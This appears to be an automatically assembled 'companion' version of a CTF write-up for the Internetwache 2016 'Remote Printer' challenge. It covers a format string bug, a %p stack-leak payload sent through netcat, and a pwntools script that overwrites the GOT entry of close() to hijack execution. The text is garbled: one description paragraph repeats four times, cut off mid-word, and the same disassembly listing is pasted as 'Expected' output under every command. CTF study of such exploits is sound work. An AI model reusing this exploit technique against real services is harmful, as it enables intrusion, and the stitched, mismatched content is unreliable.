# Internetwache CTF 2016 : Remote Printer

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3B520BAA72805113`
> Repository: ctfs/write-ups-2016
> Original path: internetwache-ctf-2016/exploit/remote-printer-80/README.md
> Source: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/internetwache-ctf-2016/exploit/remote-printer-80/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Internetwache CTF 2016
**Difficulty:** 

## Description

So this remote printer takes an address and a port and connects to the remote service. It then reads some data and outputs it. Well let's just point it to itself: The last line is the input from itself. So we probably need a listener reachable via the internet. The binary itself is rather small, it just consists of the main function and 0x08048786. The main function uses scanf to read the ip address and port and calls the second function which connects to the given ip address and port. Then receives up to 0x2000 bytes of data and then prints it. Let's take a look at the later one: We can see that the buffer, which is located on the stack, is printed using printf... oh. Classic format string

## Concept

So this remote printer takes an address and a port and connects to the remote service. It then reads some data and outputs it. Well let's just point it to itself: The last line is the input from itself. So we probably need a listener reachable via the internet. The binary itself is rather small, it just consists of the main function and 0x08048786. The main function uses scanf to read the ip address and port and calls the second function which connects to the given ip address and port. Then receives up to 0x2000 bytes of data and then prints it. Let's take a look at the later one: We can see that the buffer, which is located on the stack, is printed using printf... oh. Classic format string

## Objective

Reproduce the documented solution for Internetwache CTF 2016 : Remote Printer and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

netcat, python, pwntools

## Phases

### analysis: Write-up

So this remote printer takes an address and a port and connects to the remote service. It then reads some data and outputs it. Well let's just point it to itself: The last line is the input from itself. So we probably need a listener reachable via the internet. The binary itself is rather small, it just consists of the main function and 0x08048786. The main function uses scanf to read the ip address and port and calls the second function which connects to the given ip address and port. Then rece

```bash
nc {target_ip} 12377
This is a remote printer!
Enter IPv4 address:127.0.0.1
Enter port:12377
Thank you, I'm trying to print 127.0.0.1:12377 now!
This is a remote printer!
```

**Expected:** 0x08048815      6a00           push 0
0x08048817      6800200000     push 0x2000
0x0804881c      8d85e4dfffff   lea eax, [ebp-local_2055]
0x08048822      50             push eax
0x08048823      ff75f4         push dword [ebp - 0xc]
0x08048826      e885fdffff     call sym.imp.recv         ; recv 0x2000 to stack

[...]

0x08048844      83ec0c         sub esp, 0xc
0x08048847      8d85e4dfffff   lea eax, [ebp-local_2055]
0x0804884d      50             push eax
0x0804884e      e88dfcffff     call sym.imp.printf      ; input
0x08048853      83c410         add esp, 0x10
0x08048856      83ec0c         sub esp, 0xc
0x08048859      ff75f4         push dword [ebp - 0xc]
0x0804885c      e85ffdffff     call sym.imp.close
0x08048861      83c410         add esp, 0x10
0x08048864      90             nop

### analysis: Write-up (command 2)

So this remote printer takes an address and a port and connects to the remote service. It then reads some data and outputs it. Well let's just point it to itself: The last line is the input from itself. So we probably need a listener reachable via the internet. The binary itself is rather small, it just consists of the main function and 0x08048786. The main function uses scanf to read the ip address and port and calls the second function which connects to the given ip address and port. Then rece

Documented artifact:
$ python2 -c 'print "ABCD" + ".%p"*100' | nc -vv -l -p 4444
$ nc {target_ip} 12377
This is a remote printer!
Enter IPv4 address:X.X.X.X
Enter port:4444
Thank you, I'm trying to print X.X.X.X:4444 now!
ABCD.0xffffbcec.0x2000.(nil).(nil).(nil).(nil).0x44434241.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x70252e70.0x2e70252e.0x252e7025.0x7

**Expected:** 0x08048815      6a00           push 0
0x08048817      6800200000     push 0x2000
0x0804881c      8d85e4dfffff   lea eax, [ebp-local_2055]
0x08048822      50             push eax
0x08048823      ff75f4         push dword [ebp - 0xc]
0x08048826      e885fdffff     call sym.imp.recv         ; recv 0x2000 to stack

[...]

0x08048844      83ec0c         sub esp, 0xc
0x08048847      8d85e4dfffff   lea eax, [ebp-local_2055]
0x0804884d      50             push eax
0x0804884e      e88dfcffff     call sym.imp.printf      ; input
0x08048853      83c410         add esp, 0x10
0x08048856      83ec0c         sub esp, 0xc
0x08048859      ff75f4         push dword [ebp - 0xc]
0x0804885c      e85ffdffff     call sym.imp.close
0x08048861      83c410         add esp, 0x10
0x08048864      90             nop

### analysis: Write-up (command 3)

So this remote printer takes an address and a port and connects to the remote service. It then reads some data and outputs it. Well let's just point it to itself: The last line is the input from itself. So we probably need a listener reachable via the internet. The binary itself is rather small, it just consists of the main function and 0x08048786. The main function uses scanf to read the ip address and port and calls the second function which connects to the given ip address and port. Then rece

```python
from pwn import *  # NOQA

velf = ELF("./RemotePrinter")
gotclose = velf.got["close"]

# uses two 2-byte writes to keep printed garbage at minimum
fmtstr = p32(gotclose)
fmtstr += p32(gotclose + 2)
target = 0x08048867
x = 0x0804 - 8
y = 0x8867 - 8 - x
fmtstr += "%{}c%8$hn%{}c%7$hn".format(x, y)

log.info("trying to write to got entry @ {}".format(hex(gotclose)))
log.info("overwriting with function {}".format(hex(target)))

log.info("using format string: \n" + hexdump(fmtstr))

with open("./payload", "wb") as f:
    f.write(fmtstr)
    f.write("\n")

# use with
# cat payload | nc -v -l -p 4444
```

**Expected:** 0x08048815      6a00           push 0
0x08048817      6800200000     push 0x2000
0x0804881c      8d85e4dfffff   lea eax, [ebp-local_2055]
0x08048822      50             push eax
0x08048823      ff75f4         push dword [ebp - 0xc]
0x08048826      e885fdffff     call sym.imp.recv         ; recv 0x2000 to stack

[...]

0x08048844      83ec0c         sub esp, 0xc
0x08048847      8d85e4dfffff   lea eax, [ebp-local_2055]
0x0804884d      50             push eax
0x0804884e      e88dfcffff     call sym.imp.printf      ; input
0x08048853      83c410         add esp, 0x10
0x08048856      83ec0c         sub esp, 0xc
0x08048859      ff75f4         push dword [ebp - 0xc]
0x0804885c      e85ffdffff     call sym.imp.close
0x08048861      83c410         add esp, 0x10
0x08048864      90             nop

## Source

- Repository: `ctfs/write-ups-2016`
- Path: `internetwache-ctf-2016/exploit/remote-printer-80/README.md`
- Commit: `c7fa308d7bec1c276edaed93905e8605ed199aaf`
- URL: https://github.com/ctfs/write-ups-2016/blob/c7fa308d7bec1c276edaed93905e8605ed199aaf/internetwache-ctf-2016/exploit/remote-printer-80/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
